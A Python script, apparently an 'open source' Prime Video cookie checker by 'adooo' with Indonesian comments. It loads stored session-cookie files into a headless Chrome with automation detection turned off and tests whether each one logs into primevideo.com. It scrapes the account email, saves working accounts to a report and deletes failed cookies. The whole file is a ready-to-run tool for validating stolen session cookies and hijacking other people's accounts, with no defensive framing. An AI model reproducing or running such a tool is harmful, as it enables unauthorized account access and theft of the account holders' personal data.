#!/usr/bin/env python3
import os
import sys
import time
import glob
import shutil
from datetime import datetime

from selenium import webdriver
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from webdriver_manager.chrome import ChromeDriverManager

# ===================================================================
# KONFIGURASI WARNA CLI
# ===================================================================
BIRU = '\033[94m'
HIJAU = '\033[92m'
MERAH = '\033[91m'
RESET = '\033[0m'

# ===================================================================
# KONFIGURASI FOLDER (KHUSUS PRIME VIDEO)
# ===================================================================
COOKIE_FOLDER = "cookies_primevideo"
ACTIVE_FOLDER = "active_accounts_primevideo"
ACCOUNTS_FILE = "primevideo_accounts.txt"
LOG_FILE = "primevideo_scan_history.log"

# ===================================================================
# FUNGSI BANNER
# ===================================================================
def print_banner():
    banner = f"""
{BIRU}
┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓
┃  ██████╗ ██████╗ ██╗███╗   ███╗███████╗                 ┃
┃  ██╔══██╗██╔══██╗██║████╗ ████║██╔════╝                 ┃
┃  ██████╔╝██████╔╝██║██╔████╔██║█████╗                   ┃
┃  ██╔═══╝ ██╔══██╗██║██║╚██╔╝██║██╔══╝                   ┃
┃  ██║     ██║  ██║██║██║ ╚═╝ ██║███████╗                 ┃
┃  ╚═╝     ╚═╝  ╚═╝╚═╝╚═╝     ╚═╝╚══════╝                 ┃
┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛
         🗡️   PRIME VIDEO COOKIE CHECKER v1.0   🗡️
            by adooo · Open Source Premium
{RESET}"""
    print(banner)

# ===================================================================
# FUNGSI UTILITY
# ===================================================================
def ensure_folders():
    os.makedirs(ACTIVE_FOLDER, exist_ok=True)
    os.makedirs(COOKIE_FOLDER, exist_ok=True)

def get_all_cookie_files():
    return glob.glob(os.path.join(os.getcwd(), COOKIE_FOLDER, "*.txt"))

def parse_cookies(file_path):
    try:
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            lines = f.readlines()
        cookies = []
        for line in lines:
            line = line.strip()
            if not line or line.startswith('#'): continue
            parts = line.split('\t')
            if len(parts) >= 7:
                cookies.append({
                    'name': parts[5], 'value': parts[6], 'domain': parts[0],
                    'path': parts[2], 'secure': parts[3] == 'TRUE', 'expiry': int(parts[4]) if parts[4].isdigit() else None
                })
        return cookies if cookies else None
    except Exception:
        return None

def remove_cookie_file(file_path):
    try: os.remove(file_path); return True
    except Exception: return False

def move_cookie_file(file_path):
    try:
        shutil.move(file_path, os.path.join(os.getcwd(), ACTIVE_FOLDER, os.path.basename(file_path)))
        return True
    except Exception: return False

def log_to_file(message):
    with open(LOG_FILE, 'a', encoding='utf-8') as f:
        f.write(f"[{datetime.now().isoformat()}] {message}\n")

# ===================================================================
# CORE SCAN ENGINE (PRIME VIDEO VERSION)
# ===================================================================
def scan_file(file_path, index, total):
    file_name = os.path.basename(file_path)
    
    # BIRU saat scanning
    print(f"\r{BIRU}⏳ Scanning [{index:03}/{total:03}]: {file_name:<40}{RESET}", end='', flush=True)

    options = Options()
    options.add_argument('--headless')
    options.add_argument('--no-sandbox')
    options.add_argument('--disable-dev-shm-usage')
    options.add_argument('--disable-blink-features=AutomationControlled')
    options.add_argument('--log-level=3')
    
    service = Service(ChromeDriverManager().install())
    driver = webdriver.Chrome(service=service, options=options)
    driver.implicitly_wait(5)

    try:
        cookies = parse_cookies(file_path)
        if not cookies:
            remove_cookie_file(file_path)
            # MERAH
            print(f"\r{MERAH}❌ [{index:03}/{total:03}] INVALID FORMAT: {file_name:<40}{RESET}")
            driver.quit()
            return False

        # Buka Prime Video Login
        driver.get('https://www.primevideo.com/login')
        time.sleep(2)
        for c in cookies:
            try:
                clean_c = {'name': c['name'], 'value': c['value'], 'domain': '.primevideo.com', 'path': '/'}
                if c.get('expiry') and isinstance(c['expiry'], int): 
                    clean_c['expiry'] = c['expiry']
                driver.add_cookie(clean_c)
            except: pass

        driver.get('https://www.primevideo.com')
        time.sleep(3)

        final_url = driver.current_url
        page_source = driver.page_source

        # DETEKSI VALID PRIME VIDEO
        prime_keywords = [
            "Prime Video", "Home", "Watch", "My Stuff", "Sign out",
            "Browse", "Movies", "TV Shows", "Continue watching",
            "Recently watched", "Recommended", "Your Library"
        ]
        
        # DETEKSI PAYMENT HOLD / LOGIN PAGE
        payment_keywords = [
            "Sign in", "Join Prime", "Start your free trial", 
            "Payment method", "Update payment", "Subscription",
            "Your account", "Manage membership", "Amazon Prime",
            "30-day free trial", "Try Prime"
        ]

        is_valid = any(keyword in page_source for keyword in prime_keywords)
        is_payment = any(keyword in page_source for keyword in payment_keywords)
        is_login_page = 'login' in final_url.lower() or 'signin' in final_url.lower()

        if is_valid and not is_payment and not is_login_page:
            # HIJAU: AKUN VALID!
            try:
                email = driver.find_element(By.CSS_SELECTOR, '.account-email, .user-name, .profile-name, .email-address').text.strip()
                plan = "Prime Video Account"
            except:
                email, plan = "Unknown", "Prime Video"
            
            with open(ACCOUNTS_FILE, 'a', encoding='utf-8') as f:
                f.write(f"Email: {email}\nPlan: {plan}\nFile: {file_name}\nDate: {datetime.now()}\n{'-'*50}\n")
            
            move_cookie_file(file_path)
            log_to_file(f"SUCCESS: {email} | {plan}")
            driver.quit()
            
            print(f"\r{HIJAU}✅ [{index:03}/{total:03}] {email:<40} | {plan}{RESET}")
            return True
            
        else:
            # MERAH: GAGAL
            remove_cookie_file(file_path)
            log_to_file(f"FAILED: {file_name} (Invalid/Payment)")
            driver.quit()
            
            if is_payment:
                print(f"\r{MERAH}💳 [{index:03}/{total:03}] PAYMENT REQUIRED: {file_name:<40}{RESET}")
            elif is_login_page:
                print(f"\r{MERAH}❌ [{index:03}/{total:03}] LOGIN PAGE: {file_name:<40}{RESET}")
            else:
                print(f"\r{MERAH}❌ [{index:03}/{total:03}] INVALID LOGIN: {file_name:<40}{RESET}")
            return False

    except Exception as e:
        try: driver.quit()
        except: pass
        remove_cookie_file(file_path)
        print(f"\r{MERAH}⚠️ [{index:03}/{total:03}] SYSTEM ERROR: {file_name:<40}{RESET}")
        return False

# ===================================================================
# MAIN PROGRAM
# ===================================================================
def main():
    ensure_folders()
    print_banner()
    
    files = get_all_cookie_files()
    total = len(files)
    
    print(f"{BIRU}╔══════════════════════════════════════════╗{RESET}")
    print(f"{BIRU}║ 📂  Total Cookies Loaded: {total:03} files{RESET}")
    print(f"{BIRU}║ 🗡️  Mode: Premium Auto-Check {RESET}")
    print(f"{BIRU}╚══════════════════════════════════════════╝{RESET}")
    print()
    
    if total == 0:
        print(f"{MERAH}❌ ERROR: Folder '{COOKIE_FOLDER}' is empty!{RESET}")
        print(f"{BIRU}💡 Tip: Place your .txt files into the 'cookies_primevideo' folder and try again.{RESET}")
        print(f"{BIRU}💡 Folder 'cookies_primevideo/' has been created automatically.{RESET}")
        return

    print(f"{BIRU}▶ Initializing scan engine...{RESET}")
    time.sleep(1)
    
    success_count = 0
    
    for i, file_path in enumerate(files):
        if scan_file(file_path, i + 1, total):
            success_count += 1

    print(f"\n{BIRU}╔══════════════════════════════════════════╗{RESET}")
    if success_count > 0:
        print(f"{HIJAU}║ ✅ SCAN COMPLETED! Found {success_count} Valid Prime Video Accounts{RESET}")
        print(f"{HIJAU}║ 📁 Saved to folder: '{ACTIVE_FOLDER}'{RESET}")
        print(f"{HIJAU}║ 📝 Report saved to: '{ACCOUNTS_FILE}'{RESET}")
    else:
        print(f"{MERAH}║ ❌ SCAN COMPLETED. No usable accounts found.{RESET}")
    print(f"{BIRU}║ 🗡️ by adooo ;P{RESET}")
    print(f"{BIRU}╚══════════════════════════════════════════╝{RESET}")

if __name__ == "__main__":
    main()